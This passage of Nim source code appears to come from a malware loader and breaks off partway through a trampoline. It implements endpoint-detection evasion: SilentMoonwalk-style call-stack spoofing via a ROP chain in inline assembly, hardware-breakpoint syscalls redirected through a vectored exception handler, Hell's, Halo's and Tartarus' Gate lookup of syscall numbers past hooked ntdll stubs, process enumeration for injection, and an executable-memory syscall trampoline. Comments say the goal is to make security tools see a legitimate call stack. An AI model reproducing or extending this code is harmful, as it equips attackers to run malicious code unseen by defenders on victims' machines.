    g_spoofer.kernelBaseAddress = cast[pointer](kernelBase)

    when defined(STACK_SPOOF_DEBUG):
      echo &"[+] KERNELBASE.DLL base: 0x{cast[ByteAddress](kernelBase):016X}"

    # Find first frame: UWOP_SET_FPREG gadget
    let firstFrame = findPrologGadget(g_spoofer.kernelBaseAddress)
    if firstFrame.functionPointer == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to find first frame (UWOP_SET_FPREG)"
      return false

    g_spoofer.firstFrameFunctionPointer = firstFrame.functionPointer
    g_spoofer.firstFrameSize = firstFrame.stackSize
    g_spoofer.firstFrameRandomOffset = 0  # TODO: Randomize

    # Find second frame: UWOP_PUSH_NONVOL(RBP) gadget
    let secondFrame = findPushRbpGadget(g_spoofer.kernelBaseAddress)
    if secondFrame.functionPointer == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to find second frame (UWOP_PUSH_NONVOL RBP)"
      return false

    g_spoofer.secondFrameFunctionPointer = secondFrame.functionPointer
    g_spoofer.secondFrameSize = secondFrame.stackSize
    g_spoofer.stackOffsetWhereRbpIsPushed = secondFrame.frameOffset
    g_spoofer.secondFrameRandomOffset = 0  # TODO: Randomize

    # Find JMP [RBX] desync gadget - THE KEY COMPONENT
    let jmpGadget = findJmpRbxGadget(g_spoofer.kernelBaseAddress)
    if jmpGadget.gadgetAddress == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to find JMP [RBX] gadget (critical!)"
      return false

    g_spoofer.jmpRbxGadget = jmpGadget.gadgetAddress
    g_spoofer.jmpRbxGadgetFrameSize = jmpGadget.stackSize

    # Find ADD RSP, X stack pivot gadget
    let stackPivot = findStackPivotGadget(g_spoofer.kernelBaseAddress)
    if stackPivot.gadgetAddress == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to find ADD RSP gadget"
      return false

    g_spoofer.addRspXGadget = stackPivot.gadgetAddress
    g_spoofer.addRspXGadgetFrameSize = stackPivot.stackSize

    when defined(STACK_SPOOF_DEBUG):
      echo "\n[+] SilentMoonwalk initialization complete!"
      echo &"    First frame:  0x{cast[ByteAddress](g_spoofer.firstFrameFunctionPointer):016X} (size: 0x{g_spoofer.firstFrameSize:X})"
      echo &"    Second frame: 0x{cast[ByteAddress](g_spoofer.secondFrameFunctionPointer):016X} (size: 0x{g_spoofer.secondFrameSize:X}, RBP@0x{g_spoofer.stackOffsetWhereRbpIsPushed:X})"
      echo &"    JMP [RBX]:    0x{cast[ByteAddress](g_spoofer.jmpRbxGadget):016X} (size: 0x{g_spoofer.jmpRbxGadgetFrameSize:X})"
      echo &"    ADD RSP:      0x{cast[ByteAddress](g_spoofer.addRspXGadget):016X} (size: 0x{g_spoofer.addRspXGadgetFrameSize:X})"

    return true

  # ============================================================================
  # Spoofed Call Wrapper - ASM Stub Implementation
  # ============================================================================

  ## This is the critical stack manipulation code that performs the actual spoofing
  ## Port of DesyncSpoofer.asm from SilentMoonwalk
  ##
  ## How it works:
  ## 1. RBP tracks the REAL stack (original control flow)
  ## 2. RSP is manipulated to create FAKE frames for unwinding
  ## 3. JMP [RBX] gadget causes real execution to jump while unwinding follows fake path
  ## 4. Result: EDR/debugger sees legitimate call stack, real code executes normally

  proc spoofCall*(config: ptr SPOOFER): uint64 {.asmNoStackFrame.} =
    ## Execute a syscall with spoofed call stack using SilentMoonwalk ROP chain
    ## This is the CORE of SilentMoonwalk - all stack magic happens here
    ##
    ## Stack layout during execution:
    ##   [RBP] -> Real stack (original control flow)
    ##   [RSP] -> Fake stack (unwinding path for EDR)
    ##
    ## ROP Chain Flow:
    ##   1. JMP to syscall instruction (EAX=SSN, R10=arg1)
    ##   2. syscall executes, then RET pops AddRspXGadget address
    ##   3. ADD RSP, X adjusts stack, RET pops JmpRbxGadget address
    ##   4. JMP [RBX] dereferences RBX (points to restore addr), jumps to restore
    ##   5. Restore: RSP=RBP, restore regs, RET to original caller
    ##
    ## When EDR unwinds: sees fake KERNELBASE.DLL frames, looks legitimate
    ## Real execution: flows through ROP chain back to our restore proc
    ##
    ## Port of DesyncSpoofer.asm from klezVirus/SilentMoonwalk
    ## SPOOFER struct offsets:
    ##   32: firstFrameFunctionPointer    48: jmpRbxGadget
    ##   40: secondFrameFunctionPointer   56: addRspXGadget
    ##   64: firstFrameSize               72: firstFrameRandomOffset
    ##   80: secondFrameSize              88: secondFrameRandomOffset
    ##   96: jmpRbxGadgetFrameSize       104: addRspXGadgetFrameSize
    ##  128: stackOffsetWhereRbpIsPushed 136: jmpRbxGadgetRef
    ##  144: spoofFunctionPointer        152: returnAddress
    ##  168-224: arg01-arg08             232: ssn (DWORD)

    asm """
      .intel_syntax noprefix

      # ===== PROLOG: Save non-volatile registers in shadow space =====
      mov     [rsp+0x08], rbp
      mov     [rsp+0x10], rbx
      mov     [rsp+0x18], r12
      mov     [rsp+0x20], r13

      # Save SPOOFER pointer (RCX on entry per Windows x64 ABI)
      mov     r12, rcx

      # ===== Create JmpRbxGadgetRef: pointer to JmpRbxGadget on stack =====
      # Store JmpRbxGadget at RSP+0x28, then save address of that location
      mov     rbx, [r12+48]           # rbx = jmpRbxGadget
      mov     [rsp+0x28], rbx         # store gadget at shadow+28h
      lea     rbx, [rsp+0x28]         # rbx = address of stored gadget
      mov     [r12+136], rbx          # jmpRbxGadgetRef = &stack[28h]

      # ===== Save original stack pointer in RBP =====
      mov     rbp, rsp

      # ===== Push restore label address =====
      # After all ROP gadgets execute, JMP [RBX] will land here
      lea     rax, [rip + .Lrestore]
      push    rax

      # RBX now points to restore address on stack (for JMP [RBX] gadget)
      lea     rbx, [rsp]

      # ===== FIRST FAKE FRAME: UWOP_SET_FPREG function =====
      # Push function pointer + random offset (looks like return address)
      mov     rax, [r12+32]           # firstFrameFunctionPointer
      add     rax, [r12+72]           # + firstFrameRandomOffset
      push    rax

      # Allocate space for second frame and plant fake RBP
      mov     rax, [r12+80]           # secondFrameSize
      sub     rsp, rax

      # Plant fake saved RBP at proper offset
      # This makes stack unwinding find a "valid" frame chain
      mov     rax, [r12+152]          # returnAddress
      sub     rax, [r12+64]           # - firstFrameSize
      mov     r10, [r12+128]          # stackOffsetWhereRbpIsPushed
      mov     [rsp+r10], rax          # plant fake RBP

      # ===== SECOND FAKE FRAME: UWOP_PUSH_NONVOL(RBP) function =====
      mov     rax, [r12+40]           # secondFrameFunctionPointer
      add     rax, [r12+88]           # + secondFrameRandomOffset
      push    rax

      # ===== JMP [RBX] GADGET FRAME =====
      # Allocate frame size for JMP [RBX] gadget
      sub     rsp, [r12+96]           # jmpRbxGadgetFrameSize

      # Push pointer to restore address (JmpRbxGadgetRef)
      # JMP [RBX] will dereference this to find restore proc
      mov     rax, [r12+136]          # jmpRbxGadgetRef (points to restore)
      push    rax

      # ===== ADD RSP, X GADGET FRAME (Stack Pivot) =====
      # Allocate frame size for ADD RSP gadget (now stores actual ADD value)
      mov     r11, [r12+104]          # addRspXGadgetFrameSize = ADD RSP value
      sub     rsp, r11

      # Plant JmpRbxGadget at offset = addRspValue
      # After SUB RSP,X + PUSH + syscall;ret + ADD RSP,X:
      #   RSP ends up at (current RSP + X), so we plant at [RSP + X]
      mov     r10, [r12+48]           # jmpRbxGadget
      mov     [rsp+r11], r10          # plant at dynamic offset

      # Push AddRspXGadget address - THIS IS WHAT syscall;ret RETURNS TO
      push    qword ptr [r12+56]      # addRspXGadget

      # Store frame size reference at RBP+0x28 (for debugging/tracking)
      mov     rax, [r12+104]          # addRspXGadgetFrameSize
      mov     [rbp+0x28], rax

      # ===== SET UP STACK ARGUMENTS (args 5-8) =====
      # Syscalls with >4 args expect args 5+ at [RSP+0x28], [RSP+0x30], etc.
      # These offsets are: arg05=200, arg06=208, arg07=216, arg08=224
      mov     rax, [r12+200]          # arg05
      mov     [rsp+0x28], rax
      mov     rax, [r12+208]          # arg06
      mov     [rsp+0x30], rax
      mov     rax, [r12+216]          # arg07
      mov     [rsp+0x38], rax
      mov     rax, [r12+224]          # arg08
      mov     [rsp+0x40], rax

      # ===== SET UP REGISTER ARGUMENTS (args 1-4) =====
      # Note: We do NOT allocate shadow space here because:
      # 1. syscall doesn't need usermode shadow space (kernel transition)
      # 2. More importantly, syscall;ret's RET must pop AddRspXGadget from stack
      #    If we sub rsp, the ret would pop garbage instead of our ROP chain
      mov     r9, [r12+192]           # arg04 -> R9
      mov     r8, [r12+184]           # arg03 -> R8
      mov     rdx, [r12+176]          # arg02 -> RDX

      # Save SSN before loading arg01 (which clobbers r12 access via rcx)
      mov     r13d, [r12+232]         # Save SSN in R13D

      # Load arg01 into RCX
      mov     rcx, [r12+168]          # arg01 -> RCX

      # ===== SET UP SYSCALL REGISTERS =====
      mov     r10, rcx                # R10 = arg1 (syscall convention)
      mov     eax, r13d               # EAX = SSN

      # Get target address into r13 for the jump
      mov     r13, [r12+144]          # spoofFunctionPointer

      # ===== EXECUTE: JMP to syscall instruction =====
      # Stack state: [RSP] = AddRspXGadget address
      # After syscall;ret: RET pops AddRspXGadget -> ROP chain begins:
      #   ADD RSP,X -> RET -> pops JmpRbxGadget -> JMP [RBX] -> Restore
      jmp     r13

      # ===== RESTORE PROCEDURE =====
      # JMP [RBX] eventually lands here after ROP chain completes
    .Lrestore:
      # RAX contains syscall return value - preserve it

      # Restore original stack pointer (undoes all fake frame manipulation)
      mov     rsp, rbp

      # Restore non-volatile registers from shadow space
      mov     rbp, [rsp+0x08]
      mov     rbx, [rsp+0x10]
      mov     r12, [rsp+0x18]
      mov     r13, [rsp+0x20]

      # Return to original caller
      ret

      .att_syntax prefix
    """

  # ============================================================================
  # High-Level Syscall Wrapper
  # ============================================================================

  proc callSpoofed*(ssn: DWORD, funcAddr: pointer, arg1: uint64 = 0, arg2: uint64 = 0, arg3: uint64 = 0, arg4: uint64 = 0,
                    arg5: uint64 = 0, arg6: uint64 = 0, arg7: uint64 = 0, arg8: uint64 = 0): uint64 =
    ## High-level wrapper to call a syscall with spoofed stack (supports up to 8 arguments)
    ## Usage: callSpoofed(ssn, syscallAddr, handle, baseAddr, buffer, size)

    # Count actual arguments
    var argCount: uint64 = 0
    if arg1 != 0 or arg2 != 0 or arg3 != 0 or arg4 != 0: argCount = 4
    if arg5 != 0: argCount = 5
    if arg6 != 0: argCount = 6
    if arg7 != 0: argCount = 7
    if arg8 != 0: argCount = 8

    # Configure SPOOFER for this call
    g_spoofer.spoofFunctionPointer = funcAddr
    g_spoofer.returnAddress = nil  # TODO: Calculate proper return address
    g_spoofer.ssn = ssn           # Syscall number for EAX
    g_spoofer.nargs = argCount
    g_spoofer.arg01 = cast[pointer](arg1)
    g_spoofer.arg02 = cast[pointer](arg2)
    g_spoofer.arg03 = cast[pointer](arg3)
    g_spoofer.arg04 = cast[pointer](arg4)
    g_spoofer.arg05 = cast[pointer](arg5)
    g_spoofer.arg06 = cast[pointer](arg6)
    g_spoofer.arg07 = cast[pointer](arg7)
    g_spoofer.arg08 = cast[pointer](arg8)

    # Execute with spoofed stack!
    result = spoofCall(addr g_spoofer)


#═══════════════════════════════════════════════════════════════
# HARDWARE BREAKPOINT SYSCALLS
# No syscall instruction in loader code.
# Uses DR0 + VEH to redirect execution to legitimate ntdll syscall;ret.
#
# Flow:
#   1. Register VEH handler at init
#   2. Find syscall;ret gadget in ntdll (reuse findSyscallAddr)
#   3. For each syscall:
#      a. Store SSN + target func address in globals
#      b. Trigger INT 3 → VEH Stage 1 sets DR0 = funcAddr
#      c. Call funcAddr → CPU hits DR0 → VEH Stage 2:
#         - Sets RAX = SSN, R10 = RCX, RIP = syscall;ret
#         - Clears DR0/DR7
#      d. Execution resumes at legitimate ntdll syscall;ret
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_HWBP_SYSCALLS:

    # EXCEPTION_POINTERS structure for VEH
    type
      HWBP_EXCEPTION_RECORD {.pure.} = object
        ExceptionCode: DWORD
        ExceptionFlags: DWORD
        ExceptionRecord: ptr HWBP_EXCEPTION_RECORD
        ExceptionAddress: PVOID
        NumberParameters: DWORD
        ExceptionInformation: array[15, ULONG_PTR]

      HWBP_M128A {.pure.} = object
        Low: uint64
        High: int64

      HWBP_CONTEXT {.pure.} = object
        P1Home: uint64
        P2Home: uint64
        P3Home: uint64
        P4Home: uint64
        P5Home: uint64
        P6Home: uint64
        ContextFlags: DWORD
        MxCsr: DWORD
        SegCs: WORD
        SegDs: WORD
        SegEs: WORD
        SegFs: WORD
        SegGs: WORD
        SegSs: WORD
        EFlags: DWORD
        Dr0: uint64
        Dr1: uint64
        Dr2: uint64
        Dr3: uint64
        Dr6: uint64
        Dr7: uint64
        Rax: uint64
        Rcx: uint64
        Rdx: uint64
        Rbx: uint64
        Rsp: uint64
        Rbp: uint64
        Rsi: uint64
        Rdi: uint64
        R8: uint64
        R9: uint64
        R10: uint64
        R11: uint64
        R12: uint64
        R13: uint64
        R14: uint64
        R15: uint64
        Rip: uint64
        FltSave: array[512, byte]
        VectorRegister: array[26, HWBP_M128A]
        VectorControl: uint64
        DebugControl: uint64
        LastBranchToRip: uint64
        LastBranchFromRip: uint64
        LastExceptionToRip: uint64
        LastExceptionFromRip: uint64

      HWBP_EXCEPTION_POINTERS {.pure.} = object
        ExceptionRecord: ptr HWBP_EXCEPTION_RECORD
        ContextRecord: ptr HWBP_CONTEXT

    type PVECTORED_EXCEPTION_HANDLER = proc(exceptionInfo: ptr HWBP_EXCEPTION_POINTERS): LONG {.stdcall.}

    proc AddVectoredExceptionHandler(First: ULONG, Handler: PVECTORED_EXCEPTION_HANDLER): pointer {.stdcall, dynlib: "kernel32", importc.}
    proc RemoveVectoredExceptionHandler(Handle: pointer): ULONG {.stdcall, dynlib: "kernel32", importc.}

    # Global state for VEH handler communication
    var
      hwbpSyscallAddr: pointer = nil     # Address of syscall;ret in ntdll (found once at init)
      hwbpTargetSSN: DWORD = 0           # SSN to place in RAX
      hwbpTargetFunc: uint64 = 0         # Nt* function address for DR0 breakpoint
      hwbpActive: bool = false           # Flag: are we in a HWBP syscall?
      hwbpVehHandle: pointer = nil       # Handle from AddVectoredExceptionHandler

    proc hwbpVehHandler(exceptionInfo: ptr HWBP_EXCEPTION_POINTERS): LONG {.stdcall.} =
      ## Two-stage VEH handler:
      ## Stage 1: EXCEPTION_BREAKPOINT (from INT 3) → set DR0 breakpoint
      ## Stage 2: EXCEPTION_SINGLE_STEP (from DR0 hit) → redirect to syscall;ret

      if not hwbpActive:
        return 0  # EXCEPTION_CONTINUE_SEARCH

      let code = exceptionInfo.ExceptionRecord.ExceptionCode
      let ctx = exceptionInfo.ContextRecord

      # Stage 1: INT 3 → set hardware breakpoint
      if cast[uint32](code) == 0x80000003'u32:  # STATUS_BREAKPOINT
        ctx.Dr0 = hwbpTargetFunc
        ctx.Dr7 = (ctx.Dr7 and not 0x0F'u64) or 0x01'u64  # Enable DR0 local exact
        ctx.Rip = ctx.Rip + 1  # Skip past INT 3 (1 byte)
        return -1  # EXCEPTION_CONTINUE_EXECUTION

      # Stage 2: DR0 breakpoint hit on Nt* function → redirect to syscall;ret
      if cast[uint32](code) == 0x80000004'u32:  # STATUS_SINGLE_STEP
        if ctx.Rip == ctx.Dr0:
          ctx.R10 = ctx.Rcx                        # syscall convention: R10 = first arg
          ctx.Rax = uint64(hwbpTargetSSN)           # SSN in RAX
          ctx.Rip = cast[uint64](hwbpSyscallAddr)   # → syscall;ret in ntdll
          ctx.Dr0 = 0                               # Clear breakpoint
          ctx.Dr7 = ctx.Dr7 and not 0x01'u64
          hwbpActive = false
          return -1  # EXCEPTION_CONTINUE_EXECUTION

      return 0  # Not ours — EXCEPTION_CONTINUE_SEARCH

    proc hwbpFindSyscallRet(baseAddr: int): pointer =
      ## Search forward from baseAddr for SYSCALL;RET (0F 05 C3) in ntdll
      for i in 0 ..< 30:
        let b1 = cast[ptr byte](baseAddr + i)[]
        let b2 = cast[ptr byte](baseAddr + i + 1)[]
        if b1 == 0x0F and b2 == 0x05:
          return cast[pointer](baseAddr + i)
      return nil

    proc initHwbpSyscalls(): bool =
      ## Initialize HWBP syscall system:
      ## 1. Register VEH handler (first handler)
      ## 2. Find syscall;ret address in ntdll

      hwbpVehHandle = AddVectoredExceptionHandler(1, hwbpVehHandler)
      if hwbpVehHandle == nil:
        when defined(VERBOSE): echo "[!] Failed to register HWBP VEH handler"
        return false

      # Find a clean syscall;ret in ntdll using any exported Nt function
      let ntdll = GetModuleHandleA("ntdll.dll")
      if ntdll == 0:
        when defined(VERBOSE): echo "[!] Failed to get ntdll handle"
        return false

      let anyFunc = cast[int](GetProcAddress(ntdll, "NtClose"))
      if anyFunc == 0:
        when defined(VERBOSE): echo "[!] Failed to resolve NtClose"
        return false

      hwbpSyscallAddr = hwbpFindSyscallRet(anyFunc)
      if hwbpSyscallAddr == nil:
        when defined(VERBOSE): echo "[!] Failed to find syscall;ret in ntdll"
        return false

      when defined(VERBOSE):
        echo &"[+] HWBP syscalls initialized: VEH registered, syscall;ret at {cast[int](hwbpSyscallAddr):#x}"
      return true

    # Typed function pointers for calling Nt* functions with correct arity
    # The compiler sets up RCX/RDX/R8/R9 and stack args per x64 calling convention
    # When call funcAddr executes, DR0 fires BEFORE any code runs at funcAddr
    # VEH redirects to syscall;ret with correct SSN and args still in registers

    type
      HwbpFunc1 = proc(a1: pointer): NTSTATUS {.stdcall.}
      HwbpFunc2 = proc(a1, a2: pointer): NTSTATUS {.stdcall.}
      HwbpFunc4 = proc(a1, a2, a3, a4: pointer): NTSTATUS {.stdcall.}
      HwbpFunc5 = proc(a1, a2, a3, a4, a5: pointer): NTSTATUS {.stdcall.}
      HwbpFunc6 = proc(a1, a2, a3, a4, a5, a6: pointer): NTSTATUS {.stdcall.}
      HwbpFunc7 = proc(a1, a2, a3, a4, a5, a6, a7: pointer): NTSTATUS {.stdcall.}
      HwbpFunc8 = proc(a1, a2, a3, a4, a5, a6, a7, a8: pointer): NTSTATUS {.stdcall.}
      HwbpFunc10 = proc(a1, a2, a3, a4, a5, a6, a7, a8, a9, a10: pointer): NTSTATUS {.stdcall.}
      HwbpFunc11 = proc(a1, a2, a3, a4, a5, a6, a7, a8, a9, a10, a11: pointer): NTSTATUS {.stdcall.}

    proc hwbpCall1(ssn: DWORD, funcAddr: pointer, a1: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc1](funcAddr)(a1)

    proc hwbpCall2(ssn: DWORD, funcAddr: pointer, a1, a2: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc2](funcAddr)(a1, a2)

    proc hwbpCall4(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc4](funcAddr)(a1, a2, a3, a4)

    proc hwbpCall5(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc5](funcAddr)(a1, a2, a3, a4, a5)

    proc hwbpCall6(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5, a6: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc6](funcAddr)(a1, a2, a3, a4, a5, a6)

    proc hwbpCall7(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5, a6, a7: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc7](funcAddr)(a1, a2, a3, a4, a5, a6, a7)

    proc hwbpCall8(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5, a6, a7, a8: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc8](funcAddr)(a1, a2, a3, a4, a5, a6, a7, a8)

    proc hwbpCall10(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5, a6, a7, a8, a9, a10: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc10](funcAddr)(a1, a2, a3, a4, a5, a6, a7, a8, a9, a10)

    proc hwbpCall11(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5, a6, a7, a8, a9, a10, a11: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc11](funcAddr)(a1, a2, a3, a4, a5, a6, a7, a8, a9, a10, a11)

    # Helper to resolve Nt* function address from ntdll
    proc hwbpGetFuncAddr(name: string): pointer =
      return cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"), name))



#═══════════════════════════════════════════════════════════════
# PROCESS ENUMERATION (Toolhelp32 - for --inject-process and --rwx-hunt)
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when INJECT_PROCESS_NAME != "" or USE_RWX_HUNT:
    const TH32CS_SNAPPROCESS = 0x00000002
    const MAX_PATH = 260

    type
      PROCESSENTRY32* {.pure, final.} = object
        dwSize*: DWORD
        cntUsage*: DWORD
        th32ProcessID*: DWORD
        th32DefaultHeapID*: ULONG_PTR
        th32ModuleID*: DWORD
        cntThreads*: DWORD
        th32ParentProcessID*: DWORD
        pcPriClassBase*: LONG
        dwFlags*: DWORD
        szExeFile*: array[MAX_PATH, char]

    proc CreateToolhelp32Snapshot*(dwFlags: DWORD, th32ProcessID: DWORD): HANDLE {.stdcall, dynlib: "kernel32", importc: "CreateToolhelp32Snapshot".}
    proc Process32First*(hSnapshot: HANDLE, lppe: ptr PROCESSENTRY32): WINBOOL {.stdcall, dynlib: "kernel32", importc: "Process32First".}
    proc Process32Next*(hSnapshot: HANDLE, lppe: ptr PROCESSENTRY32): WINBOOL {.stdcall, dynlib: "kernel32", importc: "Process32Next".}

#═══════════════════════════════════════════════════════════════
# SYSCALL DEFINITIONS (Freshy Calls Trampoline Approach)
#═══════════════════════════════════════════════════════════════

when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
  type
    SyscallInfo = object
      ssn: DWORD
      address: pointer

    # CLIENT_ID structure for NtOpenProcess
    CLIENT_ID* = object
      UniqueProcess*: HANDLE
      UniqueThread*: HANDLE

    # OBJECT_ATTRIBUTES structure for NtOpenProcess
    OBJECT_ATTRIBUTES* = object
      Length*: ULONG
      RootDirectory*: HANDLE
      ObjectName*: pointer  # ptr UNICODE_STRING
      Attributes*: ULONG
      SecurityDescriptor*: PVOID
      SecurityQualityOfService*: PVOID

    # MEMORY_BASIC_INFORMATION structure for NtQueryVirtualMemory
    MEMORY_BASIC_INFORMATION* = object
      BaseAddress*: PVOID
      AllocationBase*: PVOID
      AllocationProtect*: ULONG
      RegionSize*: SIZE_T
      State*: ULONG
      Protect*: ULONG
      Type*: ULONG

  var syscallTable = initTable[string, SyscallInfo]()

  proc isHooked(address: ptr byte): bool =
    if address == nil: return true
    let firstByte = address[]
    if firstByte == 0xE9 or firstByte == 0xEB or firstByte == 0xEA: return true
    if firstByte == 0x68: return true
    if firstByte == 0x48:
      let secondByte = cast[ptr byte](cast[int](address) + 1)[]
      if secondByte == 0xB8 or secondByte == 0xBE: return true
    return false

  proc findSyscallAddr(baseAddr: int): pointer =
    ## Search forward from baseAddr for SYSCALL instruction (0F 05)
    for i in 0 ..< 30:
      let b1 = cast[ptr byte](baseAddr + i)[]
      let b2 = cast[ptr byte](baseAddr + i + 1)[]
      if b1 == 0x0F and b2 == 0x05:
        return cast[pointer](baseAddr + i)
    return nil

  proc findSyscallNumber(funcName: string): SyscallInfo =
    result.ssn = 0
    result.address = nil

    let ntdll = GetModuleHandleA("ntdll.dll")
    if ntdll == 0: return

    let funcAddr = cast[int](GetProcAddress(ntdll, funcName))
    if funcAddr == 0: return

    const
      STUB_STRIDE = 32  # ntdll syscall stubs are 32 bytes apart
      GATE_SEARCH = 500 # max neighbors to walk

    # ── TIER 1: Hell's Gate — stub is clean, read SSN directly ──
    if not isHooked(cast[ptr byte](funcAddr)):
      # Standard stub: mov r10,rcx (4C 8B D1) │ mov eax,SSN (B8 xx xx xx xx)
      # Check offset +3 for 0xB8
      if cast[ptr byte](funcAddr + 3)[] == 0xB8:
        result.ssn = cast[ptr DWORD](funcAddr + 4)[]
        result.address = findSyscallAddr(funcAddr)
        return
      # Fallback: scan first 50 bytes for 0xB8 (non-standard layout)
      for offset in 0 ..< 50:
        if cast[ptr byte](funcAddr + offset)[] == 0xB8:
          result.ssn = cast[ptr DWORD](funcAddr + offset + 1)[]
          result.address = findSyscallAddr(funcAddr + offset)
          return
      return

    # ── Stub is hooked — try Halo's Gate and Tartarus' Gate ──
    var gateType = ""

    # ── TIER 2: Halo's Gate — JMP at offset 0 (classic trampoline hook) ──
    # ── TIER 3: Tartarus' Gate — JMP at offset +3 (inline hook after prolog) ──
    if cast[ptr byte](funcAddr)[] == 0xE9 or cast[ptr byte](funcAddr + 3)[] == 0xE9:
      if cast[ptr byte](funcAddr)[] == 0xE9:
        gateType = "Halo"
      else:
        gateType = "Tartarus"

      # Walk neighboring stubs ±32 bytes to find an unhooked one
      for idx in 1 .. GATE_SEARCH:
        # Search UP (lower addresses = lower SSNs)
        let upAddr = funcAddr + 3 + (idx * -STUB_STRIDE)
        if cast[ptr byte](upAddr)[] == 0xB8:
          result.ssn = cast[DWORD](cast[ptr uint16](upAddr + 1)[]) + cast[DWORD](idx)
          break
        # Search DOWN (higher addresses = higher SSNs)
        let downAddr = funcAddr + 3 + (idx * STUB_STRIDE)
        if cast[ptr byte](downAddr)[] == 0xB8:
          result.ssn = cast[DWORD](cast[ptr uint16](downAddr + 1)[]) - cast[DWORD](idx)
          break

      if result.ssn != 0:
        # Find SYSCALL instruction from a neighbor (hooked stub won't have one)
        for idx in 1 .. GATE_SEARCH:
          let neighborUp = funcAddr + (idx * -STUB_STRIDE)
          if not isHooked(cast[ptr byte](neighborUp)):
            result.address = findSyscallAddr(neighborUp)
            if result.address != nil: break
          let neighborDown = funcAddr + (idx * STUB_STRIDE)
          if not isHooked(cast[ptr byte](neighborDown)):
            result.address = findSyscallAddr(neighborDown)
            if result.address != nil: break

        when defined(VERBOSE):
          echo &"[*] {funcName} HOOKED - resolved via {gateType}'s Gate (SSN: {result.ssn:08X})"
        return

    # All gates failed
    when defined(VERBOSE):
      echo &"[!] {funcName} - all gates failed, could not resolve SSN"

  # Freshy Calls Trampoline for INDIRECT syscalls
  when USE_INDIRECT_SYSCALLS:
    const TRAMPOLINE_SIZE = 59
    type SyscallFunc = proc(ssn: DWORD, syscallAddr: pointer): NTSTATUS {.stdcall, varargs.}

    var trampolineStub: pointer = nil
    var doSyscall: SyscallFunc = nil  # This will point to the trampoline directly

    proc allocateTrampoline(): pointer =
      # Allocate R-W-X memory for the trampoline
      let mem = VirtualAlloc(nil, TRAMPOLINE_SIZE, MEM_COMMIT or MEM_RESERVE, PAGE_EXECUTE_READWRITE)
      if mem == nil:
        when defined(VERBOSE):
          echo "[!] Failed to allocate trampoline memory"
        return nil

      # Build Freshy Calls trampoline bytecode
      var trampoline = cast[ptr UncheckedArray[byte]](mem)

      trampoline[0] = 0x41'u8   # push r13
      trampoline[1] = 0x55'u8
      trampoline[2] = 0x41'u8   # push r14
      trampoline[3] = 0x56'u8
      trampoline[4] = 0x49'u8   # mov r14, rdx
      trampoline[5] = 0x89'u8
      trampoline[6] = 0xD6'u8
      trampoline[7] = 0x49'u8   # mov r13, rcx
      trampoline[8] = 0x89'u8
      trampoline[9] = 0xCD'u8
      trampoline[10] = 0x4C'u8  # mov rcx, r8
      trampoline[11] = 0x89'u8
      trampoline[12] = 0xC1'u8
      trampoline[13] = 0x4C'u8  # mov rdx, r9
      trampoline[14] = 0x89'u8
      trampoline[15] = 0xCA'u8
      trampoline[16] = 0x4C'u8  # mov r8, [rsp+38h]
      trampoline[17] = 0x8B'u8
      trampoline[18] = 0x44'u8
      trampoline[19] = 0x24'u8
      trampoline[20] = 0x38'u8
      trampoline[21] = 0x4C'u8  # mov r9, [rsp+40h]
      trampoline[22] = 0x8B'u8
      trampoline[23] = 0x4C'u8
      trampoline[24] = 0x24'u8
      trampoline[25] = 0x40'u8
      trampoline[26] = 0x48'u8  # add rsp, 28h
      trampoline[27] = 0x83'u8
      trampoline[28] = 0xC4'u8
      trampoline[29] = 0x28'u8
      trampoline[30] = 0x4C'u8  # lea r11, [rip+0x0C]
      trampoline[31] = 0x8D'u8
      trampoline[32] = 0x1D'u8
      trampoline[33] = 0x0C'u8
      trampoline[34] = 0x00'u8
      trampoline[35] = 0x00'u8
      trampoline[36] = 0x00'u8
      trampoline[37] = 0x41'u8  # call r11
